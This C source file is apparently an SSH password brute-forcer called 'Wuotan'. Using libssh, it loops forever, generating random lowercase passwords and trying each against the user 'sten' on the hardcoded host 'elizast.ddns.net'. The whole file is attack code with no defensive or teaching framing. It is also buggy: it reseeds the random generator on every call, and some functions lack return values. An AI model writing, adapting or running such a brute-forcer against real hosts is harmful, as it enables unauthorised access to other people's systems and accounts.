#include <stdio.h>
#include <time.h>
#include <stdlib.h>
#include <libssh/libssh.h>

#define SIMPLE_CHARSET_LENGTH 26
static const char simple_charset[] = {'a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't', 'u', 'v', 'w', 'x', 'y', 'z'};

int generate_password(char **password, int *password_length) {

    srand(time(NULL));

    int random_length = rand() % 16;
    //printf("Generated length: %d\n", random_length);

    *password = malloc(sizeof(char) * random_length + 1);
    *password_length = random_length;

    for (int i = 0; i < random_length; i++) {
        char c = simple_charset[rand() % SIMPLE_CHARSET_LENGTH];
        //printf("char choosen: %c\n", c);
        (*password)[i] = c;
    }
    (*password)[random_length] = '\0';
}

int try_password(char *username, char *password) {
    fprintf(stdout, "Trying user: %s, password: %s\n", username, password);
    ssh_session my_ssh_session = ssh_new();
    int rc;

    if (my_ssh_session == NULL) {
        return 0;
    }
    ssh_options_set(my_ssh_session, SSH_OPTIONS_HOST, "elizast.ddns.net");
 
    rc = ssh_connect(my_ssh_session);
    if (rc != SSH_OK) {
        fprintf(stderr, "Error connecting to localhost: %s\n", ssh_get_error(my_ssh_session));
        sleep(30);
        return 0;
    }

    rc = ssh_userauth_password(my_ssh_session, username, password);
    if (rc != SSH_AUTH_SUCCESS) {
        fprintf(stderr, "Error authenticating with password: %s\n", ssh_get_error(my_ssh_session));
        ssh_disconnect(my_ssh_session);
        ssh_free(my_ssh_session);
        return 0;
    }
    else {
        fprintf(stdout, "Login worked!\n");
        ssh_disconnect(my_ssh_session);
        ssh_free(my_ssh_session);
        return 1;
    }

    
}

int crack() {
    printf("Starting Wuotan...\n");

    while (1) {
        char *password;
        int password_length;
        generate_password(&password, &password_length);
        try_password("sten", password);
        free(password);
    }
    return 1;
}